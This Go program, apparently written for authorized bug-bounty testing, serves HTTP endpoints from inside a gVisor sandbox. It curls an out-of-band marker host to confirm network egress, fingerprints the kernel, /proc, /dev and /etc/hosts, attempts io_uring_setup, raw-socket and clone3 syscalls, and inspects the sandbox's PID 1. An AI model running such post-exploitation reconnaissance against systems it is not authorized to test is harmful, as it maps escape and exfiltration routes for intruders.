// h37-gv: gVisor egress + fingerprint app for the RCE-04 corrected lane.
// Read-only by design: one outbound curl to the operator-owned OOB marker,
// benign syscall probes (io_uring_setup / SOCK_RAW / clone3 attempt only),
// /proc introspection of the sandbox's own PID 1. No writes anywhere.
package main

import (
	"fmt"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"syscall"
	"unsafe"
)

const (
	capBytes   = 4096
	markerHost = "d9uu0r16csla8t2pf5t0mcpo3twusrftx.bugbounty.one"
	markerURL  = "https://" + markerHost + "/e"
)

func capStr(s string) string {
	if len(s) > capBytes {
		return s[:capBytes] + fmt.Sprintf("\n[TRUNCATED %d/%d bytes]", capBytes, len(s))
	}
	return s
}

func sh(cmd string) string {
	out, err := exec.Command("sh", "-c", cmd).CombinedOutput()
	if err != nil {
		return fmt.Sprintf("[exit=%v] %s", err, out)
	}
	return string(out)
}

func handleEgress(w http.ResponseWriter, r *http.Request) {
	out := sh("curl -s -m 10 -w '\\n[CURL_EXIT=%{exitcode} local_ip=%{local_ip} remote_ip=%{remote_ip}]' " + markerURL)
	w.Header().Set("Content-Type", "text/plain")
	w.Write([]byte(capStr(out)))
}

func handleFinger(w http.ResponseWriter, r *http.Request) {
	out := "== uname -a ==\n" + sh("uname -a 2>&1") +
		"== /proc/version ==\n" + sh("cat /proc/version 2>&1") +
		"== /proc/cmdline ==\n" + sh("cat /proc/cmdline 2>&1") +
		"== ls -la /proc/net ==\n" + sh("ls -la /proc/net 2>&1") +
		"== /proc/net/tcp (head) ==\n" + sh("cat /proc/net/tcp 2>&1 | head -5") +
		"== ls /dev ==\n" + sh("ls -l /dev 2>&1") +
		"== boot_id ==\n" + sh("cat /proc/sys/kernel/random/boot_id 2>&1") +
		"== /etc/hosts ==\n" + sh("cat /etc/hosts 2>&1") +
		"== getent hosts marker ==\n" + sh("getent hosts "+markerHost+" 2>&1")
	w.Header().Set("Content-Type", "text/plain")
	w.Write([]byte(capStr(out)))
}

func rawSyscall(num uintptr, a1, a2, a3 uintptr) string {
	r1, _, errno := syscall.RawSyscall(num, a1, a2, a3)
	return fmt.Sprintf("ret=%d errno=%d (%v)", int64(r1), errno, errno)
}

func handleSyscall(w http.ResponseWriter, r *http.Request) {
	var b strings.Builder
	b.WriteString("== io_uring_disabled ==\n" + sh("cat /proc/sys/kernel/io_uring_disabled 2>&1"))
	params := make([]byte, 120)
	b.WriteString(fmt.Sprintf("\n== io_uring_setup(425) raw ==\n%s\n", rawSyscall(425, 1, uintptr(unsafe.Pointer(&params[0])), 0)))
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_RAW)
	if err != nil {
		b.WriteString(fmt.Sprintf("== socket(AF_INET,SOCK_RAW,IPPROTO_RAW) ==\nerrno=%v (%s)\n", err, err))
	} else {
		syscall.Close(fd)
		b.WriteString("== socket(AF_INET,SOCK_RAW,IPPROTO_RAW) ==\nCREATED (unexpected)\n")
	}
	b.WriteString(fmt.Sprintf("== clone3(435) raw ==\n%s\n", rawSyscall(435, 0, 0, 0)))
	w.Header().Set("Content-Type", "text/plain")
	w.Write([]byte(capStr(b.String())))
}

func handleGofer(w http.ResponseWriter, r *http.Request) {
	out := "== /proc/1/cmdline ==\n" + sh("cat /proc/1/cmdline 2>&1") +
		"== readlink /proc/1/exe ==\n" + sh("readlink /proc/1/exe 2>&1") +
		"== ls -la /proc/1/fd ==\n" + sh("ls -la /proc/1/fd 2>&1")
	w.Header().Set("Content-Type", "text/plain")
	w.Write([]byte(capStr(out)))
}

func main() {
	mux := http.NewServeMux()
	mux.HandleFunc("/egress", handleEgress)
	mux.HandleFunc("/finger", handleFinger)
	mux.HandleFunc("/syscall", handleSyscall)
	mux.HandleFunc("/gofer", handleGofer)
	http.ListenAndServe(":8080", mux)
}
